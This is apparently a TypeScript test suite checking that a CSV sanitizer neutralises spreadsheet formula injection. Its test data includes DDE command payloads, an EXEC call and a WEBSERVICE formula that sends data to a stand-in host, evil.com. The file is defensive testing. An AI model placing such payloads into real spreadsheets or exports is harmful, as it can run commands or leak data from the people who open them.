/// <reference types="vite/client" />
import { describe, it, expect } from 'vitest';

function sanitizeCsvContent(content: string): string {
  const sanitized = content.replace(/^\s+/, '').replace(/^[=+\-@]/, "'$&");
  return `"${sanitized.replace(/"/g, '""')}"`;
}

const FORMULA_INJECTIONS = [
  { input: '=SUM(A1:A10)', technique: 'Excel formula' },
  { input: '+cmd|/C calc', technique: 'LibreOffice formula' },
  { input: '-10+5-3', technique: 'Negative value injection' },
  { input: '@SUM(1,2)', technique: 'OpenOffice formula' },
  { input: '=1+2', technique: 'Simple formula' },
  { input: '=HYPERLINK("http://evil.com")', technique: 'Hyperlink injection' },
  { input: '=cmd|/C "malicious"!A0', technique: 'DDE command' },
  { input: '=MALICIOUS!A1', technique: 'Cross-sheet reference' },
  { input: '=WEBSERVICE("http://evil.com/exfil")', technique: 'WEBSERVICE exfiltration' },
  { input: '=EXEC("malware.exe")', technique: 'EXEC function' },
];

function generateVariants(input: string): Array<{ input: string; technique: string }> {
  const variants: Array<{ input: string; technique: string }> = [];
  const prefix = input[0];

  if (prefix === '=') {
    variants.push({ input: `  ${input}`, technique: 'Leading whitespace' });
    variants.push({ input: `\t${input}`, technique: 'Leading tab' });
    variants.push({ input: `\n${input}`, technique: 'Leading newline' });
    variants.push({ input: `="${input.slice(1)}"`, technique: 'Quoted formula' });
    variants.push({ input: `'${input}`, technique: 'Pre-quoted' });
  }

  return variants;
}

describe('CSV Formula Injection Protection', () => {
  describe('direct formula injections', () => {
    for (const { input, technique } of FORMULA_INJECTIONS) {
      it(`sanitizes ${technique}: "${input.slice(0, 30)}"`, () => {
        const result = sanitizeCsvContent(input);
        expect(result).toMatch(/^"'/);
        expect(result).not.toMatch(/^"=/);
        expect(result).not.toMatch(/^"\+/);
        expect(result).not.toMatch(/^"-/);
        expect(result).not.toMatch(/^"@/);
      });
    }
  });

  describe('adversarial bypass attempts', () => {
    const baseInjection = '=SUM(A1:A10)';
    const variants = generateVariants(baseInjection);

    for (const { input, technique } of variants) {
      it(`${technique}: sanitizes "${input.replace(/\n/g, '\\n').slice(0, 40)}"`, () => {
        const result = sanitizeCsvContent(input);
        expect(result).not.toMatch(/^"=/);
        expect(result).not.toMatch(/^"\+/);
        expect(result).not.toMatch(/^"-/);
        expect(result).not.toMatch(/^"@/);
      });
    }
  });

  describe('edge cases', () => {
    it('only sanitizes first character if it is formula prefix', () => {
      const result = sanitizeCsvContent('=A1+2');
      expect(result).toMatch(/^"'/);
    });

    it('does not sanitize formula chars in the middle', () => {
      const result = sanitizeCsvContent('price=5+tax');
      expect(result).toBe('"price=5+tax"');
    });

    it('already sanitized input adds second quote prefix but still safe', () => {
      const once = sanitizeCsvContent('=SUM(1,2)');
      const twice = sanitizeCsvContent(once);
      expect(twice).not.toMatch(/^"=/);
      expect(twice).not.toMatch(/^"\+/);
      expect(twice).not.toMatch(/^"-/);
      expect(twice).not.toMatch(/^"@/);
    });

    it('handles empty content', () => {
      expect(sanitizeCsvContent('')).toBe('""');
    });

    it('handles only formula char', () => {
      expect(sanitizeCsvContent('=')).toBe('"\'="');
    });

    it('handles unicode in content', () => {
      const result = sanitizeCsvContent('café = 5€');
      expect(result).toContain('café');
      expect(result).toContain('5€');
    });
  });

  describe('normalization detection rate', () => {
    const attacks = [
      { input: '=SUM(A1:A10)', desc: 'direct' },
      { input: '+cmd|/C calc', desc: 'direct' },
      { input: '-10+5-3', desc: 'direct' },
      { input: '@SUM(1,2)', desc: 'direct' },
      { input: '  =SUM(A1:A10)', desc: 'whitespace-prefixed' },
      { input: '\t=SUM(A1:A10)', desc: 'tab-prefixed' },
      { input: '\n=SUM(A1:A10)', desc: 'newline-prefixed' },
    ];

    it(`catches ${attacks.length}/${attacks.length} formula injection variants`, () => {
      let caught = 0;
      for (const { input } of attacks) {
        const result = sanitizeCsvContent(input);
        const inner = result.slice(1, -1).replace(/""/g, '"');
        if (inner.startsWith("'")) caught++;
      }
      expect(caught).toBe(attacks.length);
    });
  });
});
